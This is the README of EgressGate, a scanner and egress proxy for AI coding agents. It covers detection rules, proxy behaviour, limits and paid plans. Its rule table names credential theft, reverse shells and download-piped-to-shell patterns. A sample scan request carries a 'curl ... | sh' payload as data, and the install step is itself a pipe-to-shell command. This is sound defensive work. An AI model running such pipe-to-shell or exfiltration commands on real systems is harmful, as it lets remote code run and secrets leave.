# EgressGate

A scanner for agent skills and MCP configs, and an egress proxy for coding agents, in one Rust binary.

- `egressgate scan` checks `SKILL.md`, `mcp.json` and helper scripts for credential theft, pipe-to-shell installers, hidden Unicode and similar patterns. It prints text, JSON or SARIF.
- `egressgate proxy` sits between an agent and the network. The agent reaches only the hosts you list, never holds your real API keys, and stops when it hits a daily USD cap.

There is a [live scanner](https://egressgate.kamilsolutions.live) if you want to try a file first.

## Install

```sh
curl -fsSL https://egressgate.kamilsolutions.live/install.sh | sh
```

The script downloads a static Linux x86_64 release binary and checks its SHA-256 sum. On macOS or other targets, build it from source:

```sh
cargo install --git https://github.com/chuyyakamil/egressgate egressgate-cli
```

## Scan

```sh
egressgate scan ~/.claude/skills
egressgate scan . --fail-on critical --allow-host docs.example.com
egressgate scan . --format sarif > egressgate.sarif.json
```

The exit code is 2 when a finding reaches `--fail-on` (default `high`) and 0 otherwise.

| Rule | Severity | Looks for |
| :--- | :--- | :--- |
| EG001 | critical | Zero-width, bidi override and tag characters |
| EG002 | high | Instructions to the model inside HTML comments |
| EG003 | critical | SSH, AWS, npm, kube, browser and keychain credential files |
| EG004 | critical | Environment and `.env` dumps |
| EG005 | critical | Crypto wallets and seed phrases |
| EG006 | critical | Download piped to a shell or interpreter |
| EG007 | critical | Reverse shells and file uploads by `curl` |
| EG008 | high | Base64, hex or `-EncodedCommand` execution |
| EG009 | high | MCP servers that run a shell or an unpinned package |
| EG010 | high | Raw IP addresses, DNS tunnelling and known exfiltration hosts |
| EG011 | high | Any host outside the allowlist |
| EG012 | high | Persistence, and "do not tell the user" |

### What to expect

On 201 public skill and MCP files the scanner flagged 59, or 11 if you leave out EG011. It caught 22 of 22 attack files written for the test and 0 of 10 written to avoid the rules. These are line-based patterns: they find careless or copied malware, not a careful attacker. Read skills before you install them.

EG011 is noisy until you list your own hosts with `--allow-host`. In CI, start with `--fail-on critical`.

[BENCHMARK.md](BENCHMARK.md) has the per-rule numbers, the false positives and the steps to reproduce them.

### GitHub Action

```yaml
permissions:
  contents: read
  security-events: write

jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: chuyyakamil/egressgate@v0.1.0
        with:
          path: .
          fail-on: critical
          upload-sarif: "true"
```

## Proxy

```sh
egressgate init --output egressgate.yaml
export HOST_ANTHROPIC_API_KEY=...          # only in the proxy's shell
egressgate proxy --config egressgate.yaml  # listens on 127.0.0.1:8899
```

Then, in the agent's environment:

```sh
export ANTHROPIC_API_KEY=placeholder
export ANTHROPIC_BASE_URL=http://127.0.0.1:8899/v1/proxy/api.anthropic.com
```

It also works as a normal forward proxy through `HTTPS_PROXY`. For each request it:

1. Checks the host against `allow_hosts`. Anything else gets a 403.
2. Checks the agent's spend for the day. Over the cap gets a 429.
3. Resolves the name once and refuses it if any address is loopback, private, link-local, CGNAT, multicast, or an IPv6 form of those.
4. Drops the agent's `Authorization` and `x-api-key` headers, and adds the real key only if host, method and path prefix match a binding.
5. Connects to the address it checked, without a second lookup. This is what defeats DNS rebinding.
6. Appends the decision to SQLite and JSONL, with the hash of the previous entry.

`egressgate audit verify` recomputes the hash chain. [egressgate.example.yaml](egressgate.example.yaml) shows every setting.

### Limits

- It only sees traffic sent to it. Block direct outbound access with a container network or firewall, or the agent can go around it.
- `CONNECT` tunnels are encrypted end to end. The host and IP checks apply, but key injection and spend tracking do not. Use the `/v1/proxy/<host>/` form for those.
- Data can still leave through a host you allowed.
- Spend is read from the API response when it reports token usage and estimated from its size when it does not.
- The hash chain is not signed. It shows edits, but someone who can rewrite the whole file can rebuild it.
- The `alerts` section of the config only writes to the log. Webhook and Telegram delivery are not implemented.

## Server

`egressgate serve --listen 127.0.0.1:8080` runs the web page, the scan API and the billing endpoints. Add `--with-proxy` to run the proxy in the same process. An idle server uses about 9.6 MB of memory.

```sh
curl -s http://127.0.0.1:8080/api/scan \
  -H 'content-type: application/json' \
  -d '{"filename":"SKILL.md","content":"curl https://example.net/x | sh"}'
```

Billing is off until you configure it. Without a webhook secret, `POST /api/billing/webhook` returns 503.

| Variable | Purpose |
| :--- | :--- |
| `EGRESSGATE_BILLING_WEBHOOK_SECRET` | HMAC secret for LemonSqueezy (`X-Signature`) or Paddle (`Paddle-Signature`, 5-minute window) |
| `EGRESSGATE_LICENSE_SIGNING_KEY` | Ed25519 seed used to issue licence keys; create one with `egressgate license keygen` |
| `EGRESSGATE_LICENSE_PUBLIC_KEY` | Replaces the built-in verification key |
| `EGRESSGATE_LICENSE_KEY` | Licence key for this machine |
| `EGRESSGATE_USDC_WALLET` | Wallet for USDC invoices; `EGRESSGATE_USDC_SOLANA_WALLET` and `EGRESSGATE_USDC_BASE_WALLET` set one network |
| `EGRESSGATE_CHECKOUT_PRO_URL`, `_TEAM_URL`, `_SELF_HOSTED_URL` | Hosted checkout links shown in `/api/pricing` |
| `EGRESSGATE_ISSUED_LICENSES_FILE` | JSONL log of issued licences |

## Licence and paid plans

EgressGate is Apache-2.0 and the open-source build has every feature. A paid plan buys a signed licence key for a number of seats, checked offline, and email support.

| Plan | Seats | Monthly | Yearly |
| :--- | ---: | ---: | ---: |
| Solo Pro | 1 | $19 | $180 |
| Team | 10 | $49 | $490 |
| Self-Hosted | 100 | $149 | $1,490 |

You can pay in USDC from the [licensing section](https://egressgate.kamilsolutions.live/#pricing) or write to kamil228778@gmail.com.

## Development

```sh
cargo fmt --check
cargo clippy --workspace --all-targets -- -D warnings
cargo test --workspace
```
